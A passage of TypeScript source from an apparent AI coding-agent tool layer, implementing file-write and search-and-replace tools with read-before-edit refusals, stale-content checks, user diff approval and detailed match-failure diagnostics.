      required: ['path', 'content']
    }
  },
  async execute(input, ctx) {
    const relPath = input['path'] as string;
    let proposed = String(input['content'] ?? '');
    const reason = input['reason'] as string | undefined;

    // Where is this allowed to land? Inside the bound root is the normal case;
    // with no folder open a relative path goes to the app scratch directory
    // (so the agent can actually produce a file); an absolute path elsewhere
    // is permitted only through an approval no permission mode auto-accepts.
    // Forbidden system/credential locations throw here with their reason.
    let target: { abs: string; scope: 'inside' | 'scratch' | 'outside' };
    try {
      target = ctx.workspace.resolveWriteTarget(relPath);
      // First write with no project open: adopt the default working folder as
      // the workspace before writing. Otherwise the file lands somewhere the
      // terminal, the editor and git know nothing about — the agent would
      // report success and then `python snake_game.py` would fail on a file
      // that exists.
      if (target.scope === 'scratch') {
        await ctx.workspace.adoptScratchRoot(ctx.currentChatId);
        target = ctx.workspace.resolveWriteTarget(relPath);
      }
    } catch (err) {
      return { content: err instanceof Error ? err.message : String(err), isError: true };
    }

    // Determine current on-disk content and whether this is a create or overwrite.
    let current = '';
    let kind: 'create' | 'overwrite' = 'create';
    try {
      current =
        target.scope === 'inside'
          ? await ctx.workspace.readFile(relPath)
          : await readFileIfExists(target.abs);
      kind = 'overwrite';
    } catch {
      // File doesn't exist — treat as create.
    }

    // Read-before-edit invariant: an overwrite is destructive, and we will
    // not let the model blow away a file it has never seen in this session.
    // (Create kind is exempt — there's nothing to clobber.)
    if (
      kind === 'overwrite' &&
      target.scope === 'inside' &&
      ctx.fileStateTracker &&
      !ctx.fileStateTracker.hasBeenRead(ctx.workspace.resolvePath(relPath))
    ) {
      // Hand back the file with the refusal instead of only naming it.
      //
      // The model reaches here because it believed it was creating a file that
      // already exists — measured at 40% of write_to_file calls in one
      // workspace. Refusing alone costs three turns for one edit: refusal,
      // read_file, write. Returning the content collapses that to two, and the
      // invariant is intact either way: the write still does not happen, and
      // the model has now genuinely seen what it was about to destroy.
      //
      // Only when the file is small enough to be worth inlining. A large file
      // would blow the context on a path the model is already getting wrong,
      // so that case keeps the plain refusal and a targeted read.
      return refuseOverwrite(relPath, current, ctx, 'unread');
    }

    /**
     * Somebody else changed the file between the read and the write.
     *
     * `hasBeenRead` above asks whether the model has EVER seen this file;
     * nothing asked whether what it saw is still what is on disk. So: the
     * agent reads app.ts, the user edits it in their editor, the agent writes
     * the whole file from the content it was given, and the user's edit is
     * gone. Silently — the app's default mode is `bypass-permissions`, where
     * `shouldAutoApproveDiff` returns true and no preview ever opens.
     *
     * `replace_in_file` was never exposed to this: its SEARCH blocks are
     * matched against the bytes on disk, so a changed file fails to match and
     * says so. A whole-file write has nothing to match.
     *
     * The refusal hands the current content back and counts it as read, so the
     * model can merge rather than re-read — the same trade the refusal above
     * makes, for the same reason.
     *
     * It is asked BEFORE the partial-read gate below, because a window drawn
     * on bytes that no longer exist describes nothing. Measured the other way
     * round: read 1-200 of a 500-line file, let somebody else replace it with
     * 40 lines, and the refusal claimed "lines 1-200 of 500" and "300 line(s)
     * you have not read" — it had read none of them — and advised
     * `start_line: 201`, which against a 40-line file answers "past the end".
     */
    if (
      kind === 'overwrite' &&
      target.scope === 'inside' &&
      ctx.fileStateTracker &&
      ctx.fileStateTracker.contentDiffersFromLastRead(
        ctx.workspace.resolvePath(relPath),
        current
      )
    ) {
      return refuseOverwrite(relPath, current, ctx, 'changed');
    }

    /**
     * The model has seen only part of the file it is about to replace whole.
     *
     * `hasBeenRead` asks whether the model has ever seen the file, and a
     * windowed `read_file` satisfied it — the snapshot stores the whole text
     * whatever was shown. So: read lines 1-200 of a 2,000-line file, write
     * 200 lines back, and 1,800 lines are gone with no preview, because
     * bypass is the app's mode and the content-changed gate below compares
     * against the full snapshot and finds it unchanged.
     *
     * The recovery is `replace_in_file`, deliberately, and not "read it
     * first": telling the model to read again is what the 500-line budget
     * exists to avoid, and on a large file it would send it around the same
     * loop. A targeted edit needs no more of the file than it names.
     */
    const seen =
      kind === 'overwrite' && target.scope === 'inside'
        ? ctx.fileStateTracker?.seenExtent(ctx.workspace.resolvePath(relPath)) ?? null
        : null;
    if (seen) {
      return {
        content:
          `Refusing to overwrite "${relPath}": you have seen ${describeExtent(seen)}. ` +
          `Writing the whole file would discard the ${seen.total - seen.seenLines} line(s) you ` +
          `have not read. Use replace_in_file for a targeted change, or read the rest first ` +
          `(start_line: ${seen.gapStart}) if you really mean to rewrite it.`,
        isError: true,
        errorKind: 'refusal',
      };
    }

    // An overwrite keeps the file's existing line endings. Without this, the
    // first time the agent rewrote a file in a Windows checkout it converted
    // the whole thing to \n and produced a diff touching every line — the real
    // change buried in it. A file being created has no style to preserve.
    if (current) {
      proposed = applyEol(proposed, detectEol(current));
    }

    // No-op: content already matches, skip the approval round-trip.
    if (proposed === current) {
      return { content: 'No changes — file already matches.' };
    }

    // Validate proposed content against architectural rules before surfacing the
    // diff. The path comes from the resolved target, not resolvePath: with no
    // folder open resolvePath THROWS, and because the throw is synchronous the
    // trailing .catch never saw it — every scratch write died here with "No
    // workspace folder open" after the scope work had already allowed it.
    const violations = ctx.architectureValidator
      ? await ctx.architectureValidator.validateProposed(target.abs, proposed).catch(() => [])
      : [];
    const archNote = architectureNote(violations);
    const preflight = target.scope === 'inside'
      ? await lspPreflight(relPath, current, proposed, ctx)
      : NO_PREFLIGHT;
    const preflightNote = preflight.note;

    const response = await ctx.requestDiffApproval({
      // Outside the root the full path IS the identity — a bare filename would
      // hide where the write actually lands.
      path: target.scope === 'inside' ? relPath : target.abs,
      current,
      proposed,
      kind,
      reason,
      violations: violations.length > 0 ? violations : undefined,
      ...(target.scope !== 'inside' ? { scope: target.scope } : {}),
    });

    const externalNote = response.externalChangeOverride
      ? '\n\nNote: applied despite an external change to this file — the external edit was overwritten.'
      : '';

    switch (response.decision) {
      case 'apply': {
        try {
          if (target.scope === 'inside') {
            await ctx.workspace.writeFile(relPath, proposed);
            ctx.fileStateTracker?.recordRead(ctx.workspace.resolvePath(relPath), proposed);
          } else {
            await ctx.workspace.writeResolved(target, proposed);
            ctx.fileStateTracker?.recordRead(target.abs, proposed);
          }
          const verifyMarker = target.scope === 'inside' ? await autoVerifyAfterWrite(relPath, ctx) : '';
          const syntaxNote = syntaxCheckAfterWrite(relPath, proposed);
          return {
            content: `Wrote ${target.abs} (${proposed.length} chars).${externalNote}${archNote}${preflightNote}${syntaxNote}${verifyMarker}`,
            display: preflight.display,
          };
        } catch (err) {
          return {
            content: `Failed to write ${relPath}: ${err instanceof Error ? err.message : String(err)}`,
            isError: true
          };
        }
      }
      case 'edit': {
        const edited = response.edited ?? proposed;
        try {
          if (target.scope === 'inside') {
            await ctx.workspace.writeFile(relPath, edited);
            ctx.fileStateTracker?.recordRead(ctx.workspace.resolvePath(relPath), edited);
          } else {
            await ctx.workspace.writeResolved(target, edited);
            ctx.fileStateTracker?.recordRead(target.abs, edited);
          }
          const verifyMarker = target.scope === 'inside' ? await autoVerifyAfterWrite(relPath, ctx) : '';
          const syntaxNote = syntaxCheckAfterWrite(relPath, edited);
          return {
            content: `Wrote ${target.abs} with user edits (${edited.length} chars).${externalNote}${archNote}${preflightNote}${syntaxNote}${verifyMarker}${editedApplyNote(response.instruction)}`,
            display: preflight.display
          };
        } catch (err) {
          return {
            content: `Failed to write ${relPath}: ${err instanceof Error ? err.message : String(err)}`,
            isError: true
          };
        }
      }
      case 'reject':
        return { content: rejectionContent('User rejected the write.', response.instruction), isError: true };
    }
  }
};

/**
 * replace_in_file — Cline-style SEARCH/REPLACE blocks. Applied in order;
 * whitespace-tolerant fuzzy fallback when exact match fails. Pauses for
 * user diff approval before touching disk.
 */
/**
 * What to say when the edit itself threw.
 *
 * The read-before-edit guard already answers the model that never read the
 * file. This is the other case: a file that WAS read and has since gone — a
 * write the user rejected, an `rm` from `execute_command`, a rename. It used
 * to reach the model as Node's own sentence, which names the absolute path
 * twice and the fix zero times, and it was two of the four fault shapes in a
 * measured `gpt-oss:20b-cloud` eval run.
 *
 * The path is repo-relative and appears ONCE, and the first line carries the
 * fix — `faultShapeOf` keeps only that line with the numbers blanked, so it is
 * the whole of what telemetry and Marginalia's pitfalls ever learn from this.
 */
export function describeEditFailure(err: unknown, relPath: string): string {
  const code = (err as NodeJS.ErrnoException | null)?.code;
  if (code === 'ENOENT') {
    return (
      `"${relPath}" no longer exists, so there is nothing to search. ` +
      `Use write_to_file to create it, or list_files to find where it moved.`
    );
  }
  const said = err instanceof Error ? err.message : String(err);
  return `Failed to edit "${relPath}": ${said}`;
}

export const replaceInFileTool: Tool = {
  capability: 'write',
  destructive: true,
  definition: {
    name: 'replace_in_file',
    description:
      'Apply targeted edits to an existing file. Each edit replaces one exact occurrence; ' +
      'they apply in order, each against the result of the last. An empty replacement deletes. ' +
      'The result shows the edited lines as the file now has them.',
    input_schema: {
      type: 'object',
      properties: {
        path: { type: 'string', description: 'File path to edit, relative to workspace root or absolute.' },
        edits: {
          type: 'array',
          description: 'The changes to make.',
          items: {
            type: 'object',
            properties: {
              search: { type: 'string', description: 'Exact text from the file, copied character for character.' },
              replace: { type: 'string', description: 'What to put in its place. Empty string deletes.' }
            },
            required: ['search', 'replace']
          }
        },
        diff: { type: 'string', description: 'Alternative to edits: SEARCH/REPLACE blocks (<<<<<<< SEARCH / ======= / >>>>>>> REPLACE).' },
        reason: { type: 'string', description: 'One short sentence, in the language the user writes in, saying what this change does. Shown as the live status while it runs: "Creating the landing page", "Wiring the note command into the CLI".' }
      },
      required: ['path']
    }
  },
  async execute(input, ctx) {
    const relPath = input['path'] as string;
    const filePath = ctx.workspace.resolvePath(relPath);
    const diff = String(input['diff'] ?? '');
    const reason = input['reason'] as string | undefined;

    // Structured edits win when both arrive: they are the ones the provider
    // validated, and silently applying a second, different set of changes
    // from `diff` is the worse of the two surprises.
    let edits = readEdits(input['edits']);
    if (edits && 'error' in edits) {
      return { content: edits.error, isError: true };
    }
    if (!edits && !diff.trim()) {
      // Claude Code's `Edit` shape, which this tool is aliased to by name.
      const flat = flatEdit(input);
      if (flat) edits = { blocks: [flat] };
    }
    if (!edits && !diff.trim()) {
      return {
        content:
          'Nothing to apply. Send `edits`: [{search, replace}] — or `diff` with SEARCH/REPLACE blocks.',
        isError: true
      };
    }
    const ignoredDiffNote = edits && diff.trim() ? ' The `diff` argument was ignored.' : '';

    // Read-before-edit invariant — an edit operates on remembered content.
    // If the model never read this file it is guessing at SEARCH text.
    if (ctx.fileStateTracker && !ctx.fileStateTracker.hasBeenRead(filePath)) {
      const current = await fs.readFile(filePath, 'utf-8').catch(() => null);
      if (current === null) {
        return {
          content:
            `Refusing to edit "${relPath}": you have not read this file in the current session, ` +
            `and it could not be read now either. Check the path with list_files.`,
          isError: true,
          errorKind: 'refusal',
        };
      }
      return refuseUnreadEdit(relPath, filePath, current, edits ? edits.blocks : parseSearchReplace(diff), ctx);
    }

    try {
      const onDisk = await fs.readFile(filePath, 'utf-8');
      let blocks = edits ? edits.blocks : parseSearchReplace(diff);
      let recoveredNote = ignoredDiffNote;

      if (blocks.length === 0) {
        const recovered = recoverSearchReplace(diff);
        if (recovered.blocks.length === 0) {
          return {
            content: diagnoseSearchReplace(diff),
            isError: true
          };
        }
        blocks = recovered.blocks;
        recoveredNote +=
          ` Note: the diff had no "=======" divider and ">>>>>>> REPLACE" was read as the divider for ${blocks.length} block(s)` +
          (recovered.skipped > 0 ? `; ${recovered.skipped} block(s) with no replacement text were skipped` : '') +
          '. The divider between the search text and the replacement is "=======".';
      }

      // A block that BEGAN and never finished.
      //
      // The parser returns the blocks it could read, so a diff whose second
      // block was cut parses to one — and this call used to apply that one and
      // report success, with nothing in the result naming the block that never
      // arrived. The same cut inside the FIRST block parses to nothing and
      // fails loudly, which is why this hid: it needs a complete block in
      // front of the cut to appear at all.
      //
      // Refusing the whole call is the answer this tool already gives when a
      // block fails to MATCH — all or nothing. A block that never finished
      // arriving is not the smaller problem.
      const tail = edits ? null : unfinishedTail(diff);
      if (tail) {
        const shown = tail.length > 300 ? tail.slice(0, 300) + '\n…' : tail;
        return {
          content:
            `Read ${blocks.length} complete block(s), and then the diff stops partway through another one. Nothing was applied.\n\n${shown}\n\n` +
            'The block never finished: that is what a cut-off argument looks like, not a marker you forgot. ' +
            'Send these edits again in smaller pieces — several short items in `edits` cannot be cut the way one long `diff` can.',
          isError: true
        };
      }

      const escaped = blocks.findIndex(isDoubleEscapedReplace);
      if (escaped >= 0) {
        return {
          content:
            `Block ${escaped + 1}'s replacement has no line breaks, only the two characters "\\n" where they should be — ` +
            'the text was escaped twice. Nothing was applied: written as sent, the file would collapse onto one line. ' +
            'Send the replacement with real line breaks, exactly as the search text has them.',
          isError: true,
        };
      }

      // Match in normalised space; restore the file's own ending before it is
      // shown to the user or written back. See normalizeEol.
      const eol = detectEol(onDisk);
      const current = normalizeEol(onDisk);
      let proposed = current;
      const failures: MatchFailure[] = [];
      let reanchored = 0;
      let relaxed = 0;
      // Counted apart from `relaxed` because it is not the same event. The
      // whitespace levels match text the model HAD, spelled differently. A
      // block anchor matches on the first and last line with as little as half
      // the middle agreeing — so lines the model never had were inside the
      // span that got replaced. Reporting both as "whitespace or indentation"
      // told the model its stale anchor was fine, and it sent the next one the
      // same way.
      let anchored = 0;
      const countLevel = (level: string): void => {
        if (level === 'block-anchor') anchored++;
        else if (level !== 'exact') relaxed++;
      };

      for (const b of blocks) {
        const match = findSearchMatch(proposed, b.search);
        if (match.kind === 'match') {
          proposed = applySearchMatch(proposed, match, b.replace);
          countLevel(match.level);
          continue;
        }
        if (match.kind === 'ambiguous') {
          failures.push({
            search: b.search,
            nearest: null,
            ambiguous: match.lines,
            neighbours: neighboursOf(proposed, match.lines, b.search),
          });
          continue;
        }
        // Fast-model re-anchor: repair the stale SEARCH text against the real
        // buffer instead of failing the whole call. Capped per call; the
        // repaired anchor must itself resolve to exactly one place.
        if (ctx.secrets && reanchored < MAX_REANCHOR_BLOCKS_PER_CALL) {
          const repaired = await reanchorSearch(proposed, b.search, b.replace, {
            secrets: ctx.secrets,
            ...(ctx.providerId ? { providerId: ctx.providerId } : {}),
            signal: ctx.signal,
          });
          const again = repaired !== null ? findSearchMatch(proposed, repaired) : null;
          if (again && again.kind === 'match') {
            proposed = applySearchMatch(proposed, again, b.replace);
            reanchored++;
            // A repaired anchor that itself only landed by block anchor is
            // twice removed from what the file says; it earns the same warning.
            countLevel(again.level);
            continue;
          }
        }
        failures.push({ search: b.search, nearest: nearestRegion(current, b.search) });
      }

      if (failures.length > 0) {
        return { content: describeMatchFailures(failures, blocks.length), isError: true };
      }
      const reanchorNote =
        (reanchored > 0 ? ` (${reanchored} block(s) re-anchored via fast model)` : '') +
        (relaxed > 0 ? ` (${relaxed} block(s) matched after whitespace or indentation differences — copy from the file exactly next time)` : '') +
        (anchored > 0
          ? ` (WARNING: ${anchored} block(s) matched only on their first and last line — lines between them differed from your SEARCH and were replaced anyway. Your copy of this file is out of date: read it before editing it again.)`
          : '');

      // No-op: all blocks were identity replacements.
      if (proposed === current) {
        return { content: 'No changes — every SEARCH block matched the proposal exactly.' };
      }

      const patchViolations = ctx.architectureValidator
        ? await ctx.architectureValidator.validateProposed(filePath, proposed).catch(() => [])
        : [];
      const archNote = architectureNote(patchViolations);
      const preflight = await lspPreflight(relPath, current, proposed, ctx);
      const preflightNote = preflight.note;

      const response = await ctx.requestDiffApproval({ path: relPath, current, proposed, kind: 'patch', reason, violations: patchViolations.length > 0 ? patchViolations : undefined });

      switch (response.decision) {
        case 'apply': {
          const written = applyEol(proposed, eol);
          // Through the workspace, like write_to_file: it is what tells the
          // index the file moved.
          await ctx.workspace.writeFile(relPath, written);
          ctx.fileStateTracker?.recordEdit(filePath, written);
          const verifyMarker = await autoVerifyAfterWrite(relPath, ctx);
          const syntaxNote = syntaxCheckAfterWrite(relPath, proposed);
          return {
            content: `Applied ${blocks.length} block(s) to ${filePath}.${recoveredNote}${reanchorNote}${archNote}${preflightNote}${syntaxNote}${verifyMarker}${echoEditedRegions(current, proposed)}`,
            display: preflight.display,
          };
        }
        case 'edit': {
          const written = applyEol(response.edited ?? proposed, eol);
          await ctx.workspace.writeFile(relPath, written);
          ctx.fileStateTracker?.recordEdit(filePath, written);
          const verifyMarker = await autoVerifyAfterWrite(relPath, ctx);
          const syntaxNote = syntaxCheckAfterWrite(relPath, written);
          return {
            content: `Applied ${blocks.length} block(s) to ${filePath} with user edits.${reanchorNote}${archNote}${preflightNote}${syntaxNote}${verifyMarker}${editedApplyNote(response.instruction)}${echoEditedRegions(current, normalizeEol(response.edited ?? proposed))}`,
            display: preflight.display,
          };
        }
        case 'reject':
          return { content: rejectionContent('User rejected the patch.', response.instruction), isError: true };
      }
    } catch (err) {
      return { content: describeEditFailure(err, relPath), isError: true };
    }
  }
};

/**
 * The edits argument, or why it cannot be used.
 *
 * `replace_in_file` is the only tool on this machine with a real fault rate —
 * 81 calls, 9 faults — and not one of those nine was a SEARCH that failed to
 * match. Six were the model failing to produce the marker envelope: five
 * missing `=======`, one missing `>>>>>>> REPLACE`. The diagnostic already
 * quotes the canonical shape, and the same broken block came back anyway,
 * because reproducing three exact marker lines is a thing open-weight models
 * are bad at. Structure that lives in the tool arguments is validated by the
 * provider's own schema and repaired by `json-repair` before it ever gets
 * here.
 *
 * `null` means "not supplied" — a different answer from "supplied and wrong",
 * which names the offending item so the re-issue is one item's work.
 */
/**
 * One edit written flat, the way Claude Code's `Edit` takes it.
 *
 * `Edit` is aliased to this tool by name, and it carries `old_string` /
 * `new_string` at the TOP level rather than inside an `edits` array. The
 * argument aliases cannot move those two: they only repair a field the schema
 * marks REQUIRED, and neither is. So a model following that convention got the
 * tool right, the path right, and "Nothing to apply".
 *
 * Read only when `edits` and `diff` are both absent — a call that brought
 * either is not this shape and must not be second-guessed.
 */
export function flatEdit(input: Record<string, unknown>): SearchReplaceBlock | null {
  const pick = (...keys: string[]): string | null => {
    for (const k of keys) {
      const v = input[k];
      if (typeof v === 'string') return v;
    }
    return null;
  };
  const search = pick('search', 'old_string', 'old_str', 'old');
  if (search === null || search === '') return null;
  const replace = pick('replace', 'new_string', 'new_str', 'new');
  // A missing replacement is not a deletion here: the flat shape always names
  // both sides, so its absence means the call was cut short.
  if (replace === null) return null;
  return { search, replace };
}

export function readEdits(raw: unknown): { blocks: SearchReplaceBlock[] } | { error: string } | null {
  if (raw === undefined || raw === null) return null;
  let value = raw;
  if (typeof value === 'string') {
    // A model asked for a nested structure often sends it as JSON text.
    const text = value.trim();
    if (!text) return null;
    try {
      value = JSON.parse(text);
    } catch {
      return { error: '`edits` was a string that is not JSON. Send it as an array of {search, replace} objects.' };
    }
  }
  if (!Array.isArray(value)) {
    return { error: '`edits` must be an array of {search, replace} objects.' };
  }
  if (value.length === 0) {
    return { error: '`edits` was empty. Send at least one {search, replace}, or use `diff`.' };
  }
  const blocks: SearchReplaceBlock[] = [];
  for (let i = 0; i < value.length; i++) {
    const item = value[i];
    if (typeof item !== 'object' || item === null) {
      return { error: `edits[${i}] is not an object. Each item is {search, replace}.` };
    }
    const o = item as Record<string, unknown>;
    const search = o['search'];
    const replace = o['replace'];
    if (typeof search !== 'string' || search.length === 0) {
      return { error: `edits[${i}].search must be the exact text to find, copied from the file.` };
    }
    // Not defaulted to '': a missing replacement and a deliberate deletion
    // look identical, and guessing between them deletes code.
    if (typeof replace !== 'string') {
      return { error: `edits[${i}].replace is missing. Send "" to delete the text, or the new text.` };
    }
    blocks.push({ search, replace });
  }
  return { blocks };
}

export interface NearestRegion {
  /** 1-based line number of the first line shown. */
  startLine: number;
  lines: string[];
  /** 0..1 — how close the best-matching line came to the SEARCH's first line. */
  score: number;
}

/** Dice coefficient over character bigrams — cheap, order-aware enough. */
function bigramSimilarity(a: string, b: string): number {
  const grams = (s: string): Map<string, number> => {
    const m = new Map<string, number>();
    const t = s.replace(/\s+/g, ' ').trim();
    for (let i = 0; i + 1 < t.length; i++) {
      const g = t.slice(i, i + 2);
      m.set(g, (m.get(g) ?? 0) + 1);
    }
    return m;
  };
  const ga = grams(a);
  const gb = grams(b);
  if (ga.size === 0 || gb.size === 0) return 0;
  let shared = 0;
  for (const [g, n] of ga) shared += Math.min(n, gb.get(g) ?? 0);
  let total = 0;
  for (const n of ga.values()) total += n;
  for (const n of gb.values()) total += n;
  return (2 * shared) / total;
}

// Low on purpose. The report says "closest region", not "the region" — the
// real failure this was built from (ESM import remembered, CJS on disk)
// scores 0.33 on bigram Dice, and a slightly wrong anchor still beats the
// nothing it replaced.
const NEAREST_MIN_SCORE = 0.25;
const NEAREST_CONTEXT_LINES = 2;

/**
 * Where in the file the model was probably looking.
 *
 * A SEARCH block that fails to match is almost never about the wrong file; it
 * is the right region remembered slightly wrong — a line the model paraphrased,
 * an import that had already been changed by its own earlier edit. Reporting
 * only the text that failed sent it back to guess again from the same memory.
 * This anchors on the block's first non-empty line, finds the file line most
 * like it, and hands back that neighbourhood with line numbers, so the next
 * SEARCH can be copied from the file rather than recalled. Null when nothing in
 * the file resembles it, which is its own answer.
 */
export function nearestRegion(haystack: string, needle: string): NearestRegion | null {
  const needleLines = needle.split('\n');
  const anchor = needleLines.find((l) => l.trim().length > 0);
  if (!anchor) return null;
  const fileLines = haystack.split('\n');

  let bestIdx = -1;
  let bestScore = 0;
  for (let i = 0; i < fileLines.length; i++) {
    const line = fileLines[i]!;
    if (!line.trim()) continue;
    const s = bigramSimilarity(line, anchor);
    if (s > bestScore) {
      bestScore = s;
      bestIdx = i;
    }
  }
  if (bestIdx === -1 || bestScore < NEAREST_MIN_SCORE) return null;

  const start = Math.max(0, bestIdx - NEAREST_CONTEXT_LINES);
  const end = Math.min(fileLines.length, bestIdx + needleLines.length + NEAREST_CONTEXT_LINES);
  return { startLine: start + 1, lines: fileLines.slice(start, end), score: bestScore };
}

/** The rejection a model can act on: what missed, and where the file differs. */
export interface MatchFailure {
  search: string;
  nearest: NearestRegion | null;
  /** 1-based line numbers where the SEARCH matched — more than one, so none was edited. */
  ambiguous?: number[];
  /** For each ambiguous match, in the same order: the nearest line above and
   *  below it at which the copies stop being identical — the text that can
   *  tell them apart. See `neighboursOf`. */
  neighbours?: MatchNeighbours[];
}

/** A file line, 1-based, with its text. */
export interface Neighbour {
  line: number;
  text: string;
}

/** Where one ambiguous match can be told apart from the others; null at the
 *  edge of the file. */
export interface MatchNeighbours {
  above: Neighbour | null;
  below: Neighbour | null;
}

/** How far out from identical copies the rejection looks for a line that
 *  differs. Past this the copies are a region, not a block, and the advice
 *  falls back to "include enough surrounding lines". */
const NEIGHBOUR_REACH = 40;

/**
 * A replacement that was JSON-escaped one time too many.
 *
 * Measured 2026-09-22 on gpt-oss:20b: a multi-line SEARCH matched, and its
 * REPLACE arrived as one line carrying `\n` as two characters. The tool
 * applied it and said so; `src/math.js` became a single line that no longer
 * parsed, and the model spent twenty calls reading it back. The syntax note
 * after the write came too late — the file was already broken.
 *
 * The shape is narrow on purpose: the SEARCH spans lines, the REPLACE spans
 * none, and it holds at least two escaped newlines. A one-line replacement
 * that legitimately contains `'\n'` in a string literal replaces a one-line
 * SEARCH, and passes.
 */
export function isDoubleEscapedReplace(block: { search: string; replace: string }): boolean {
  if (!block.search.replace(/\n+$/, '').includes('\n')) return false;
  if (block.replace.includes('\n')) return false;
  return (block.replace.match(/\\n/g) ?? []).length >= 2;
}

/**
 * The line above and the line below each place a SEARCH matched.
 *
 * "Include enough surrounding lines" was the whole of the advice, and the
 * model had no surrounding lines to include: it had sent the text it wanted
 * gone, and the file held that text twice. Measured 2026-09-22 on
 * gpt-oss:120b, deleting a pasted duplicate of a function body: six calls,
 * six identical rejections, each resending the same block with a newline
 * moved, then a whole-file rewrite. The two copies differ one line out —
 * one sits under its `function` header, the other under the previous
 * function's closing brace — so showing that line IS the fix.
 *
 * One line out is not always where they differ. Two functions with the same
 * body agree for the whole body: a SEARCH of `return value;` has `  }` above
 * both copies and `}` below both, and the rejection used to show exactly that
 * and tell the model to add "the neighbouring line that differs" — a line
 * that did not exist (eval `duplicate-block`, 2026-09-24: two refused calls
 * before the model found the signature on its own). So each side walks out
 * until the copies disagree, up to NEIGHBOUR_REACH lines, and reports the line
 * where they do; a side that never disagrees reports its immediate neighbour.
 */
export function neighboursOf(content: string, starts: readonly number[], search: string): MatchNeighbours[] {
  const lines = content.split('\n');
  const span = search.replace(/\n+$/, '').split('\n').length;
  const at = (index: number): Neighbour | null =>
    index >= 0 && index < lines.length ? { line: index + 1, text: lines[index]! } : null;
  const up = (start: number, k: number): number => start - 1 - k;
  const down = (start: number, k: number): number => start - 2 + span + k;
  /** The first distance at which the copies' lines on this side disagree. */
  const apartAt = (step: (start: number, k: number) => number): number => {
    for (let k = 1; k <= NEIGHBOUR_REACH; k++) {
      const texts = starts.map((s) => at(step(s, k))?.text ?? null);
      if (texts.some((t) => t !== texts[0])) return k;
      if (texts[0] === null) break;
    }
    return 1;
  };
  const kUp = apartAt(up);
  const kDown = apartAt(down);
  return starts.map((s) => ({ above: at(up(s, kUp)), below: at(down(s, kDown)) }));
}

/**
 * Why the SEARCH blocks missed, in one word, for the head line.
 *
 * Three different failures live under "did not match" and each has its own
 * fix: a block that matches in several places wants more context, one that
 * missed near a region the file DOES hold wants the text copied from there,
 * and one nothing resembles wants the file read again. The body has always
 * said which; the head line said only how many.
 *
 * That head line is what the model reads first, and it is also the whole of
 * what the telemetry keeps: `faultShapeOf` takes the first line and blanks
 * every number, so every SEARCH miss in the workspace collapsed to the single
 * shape `Failed to match <n>/<n> block(s).` Measured on this machine,
 * `replace_in_file` is the highest-fault tool in the app — 9 faults in 81
 * calls — and the one lesson it could teach was a count. The store's own
 * comment says what shapes are for: a rate "teaches hesitation", a shape
 * "teaches the fix".
 */
function missKind(failures: ReadonlyArray<MatchFailure>): string {
  if (failures.some((f) => f.ambiguous && f.ambiguous.length > 0)) {
    return 'SEARCH matched more than one place';
  }
  if (failures.some((f) => f.nearest)) return 'SEARCH not found, nearest region shown';
  return 'SEARCH not found, nothing in the file resembles it';
}

/** Where a SEARCH block and the region it nearly matched stop agreeing. */
export interface SearchDivergence {
  /** 1-based line within the SEARCH text. */
  searchLine: number;
  /** 1-based line in the file. */
  fileLine: number;
  /** What the model sent on that line. */
  sent: string;
  /** What the file has there. */
  found: string;
}

/**
 * The first line of a SEARCH that the file does not agree with.
 *
 * A miss whose first line IS in the file is a long block with one line of
 * drift, and the answer to it was the whole nearest region — in the archive,
 * a 4,158-character, 102-line dump for a ninety-five line SEARCH of a
 * function whose opener was on line 57 exactly as sent. The model was left to
 * diff a page by eye, and paid for the page.
 *
 * Aligning on the SEARCH is what makes this safe to say. Without an alignment
 * the two are unrelated texts and "line 1 differs" is true and useless, so
 * this returns null and the region is shown as before.
 *
 * The alignment is a SEARCH, not a first hit, and it used to be `indexOf` of
 * `wanted[0]`. Two ordinary shapes broke that, and both broke it the same
 * way — the walk came out offset, so every comparison after it was between
 * unrelated lines and the report named a real file line, printed two sides,
 * and said "Fix that line". A region dump is verbose; this is WRONG, which is
 * worse, and it replaced the dump.
 *
 *   - A LEADING BLANK LINE, which is how a model pads a block. `nearestRegion`
 *     skips those — it anchors on the first non-blank line, which is why the
 *     window sits where it does — while `indexOf('')` landed on the region's
 *     own first blank, wherever that was. Measured against the archive's own
 *     failure: it named `def main():`, a line the region holds spelled exactly
 *     as sent, as the line to change.
 *   - A FIRST LINE THAT REPEATS — `}`, `  });`, a bare `return`. The first
 *     occurrence is rarely the block's, so the SEARCH was diffed against the
 *     wrong function.
 *
 * So: anchor on the same line `nearestRegion` did, and among its occurrences
 * take the one that agrees longest. Ties keep the earliest, which is the old
 * behaviour where the old behaviour was right.
 */
export function firstDivergence(
  search: string,
  nearest: NearestRegion | null | undefined
): SearchDivergence | null {
  if (!nearest || nearest.lines.length === 0) return null;
  const wanted = normalizeEol(search).split('\n');

  const anchorIdx = wanted.findIndex((l) => l.trim().length > 0);
  if (anchorIdx === -1) return null;
  const anchorLine = wanted[anchorIdx]!;

  // How far the SEARCH keeps agreeing from a candidate placement of its
  // anchor, so the best placement can be chosen rather than the first.
  const agreementFrom = (at: number): number => {
    let n = 0;
    // Running off the end of the region needs no test of its own: `undefined`
    // is never equal to a line, and the bound on the left keeps the right
    // side a string.
    while (anchorIdx + n < wanted.length && nearest.lines[at + n] === wanted[anchorIdx + n]) {
      n++;
    }
    return n;
  };

  let best = -1;
  let bestAgreement = -1;
  for (let i = 0; i < nearest.lines.length; i++) {
    if (nearest.lines[i] !== anchorLine) continue;
    const agreement = agreementFrom(i);
    if (agreement > bestAgreement) {
      bestAgreement = agreement;
      best = i;
    }
  }
  if (best === -1) return null;

  // Where `wanted[0]` sits in the region. Negative when the SEARCH's padding
  // reaches above the window, and then there is nothing above to compare
  // against, so the walk starts at the anchor instead of inventing lines.
  const offset = best - anchorIdx;
  const from = offset < 0 ? anchorIdx : 0;

  for (let i = from; i < wanted.length; i++) {
    const there = nearest.lines[offset + i];
    // The region ran out before the SEARCH did. Nothing here disagrees; the
    // window is simply too short to say, so let the region speak.
    if (there === undefined) return null;
    if (there !== wanted[i]) {
      return {
        searchLine: i + 1,
        fileLine: nearest.startLine + offset + i,
        sent: wanted[i] ?? '',
        found: there,
      };
    }
  }
  return null;
}

/**
 * Do these two lines read the same to someone who cannot see whitespace?
 *
 * The report names the line that drifted and prints both sides. When the
 * difference is a tab against spaces, or a trailing space, or a carriage
 * return, it prints two lines that LOOK IDENTICAL and asserts they disagree —
 * and the only move left is the shell. Measured in this machine's archive: of
 * 63 `execute_command` calls, 18 are `cat -A script.js` or
 * `sed -n '12p' script.js | cat -A`, which is the model asking for the bytes
 * of one line because the report would not show them.
 */
function readsTheSame(a: string, b: string): boolean {
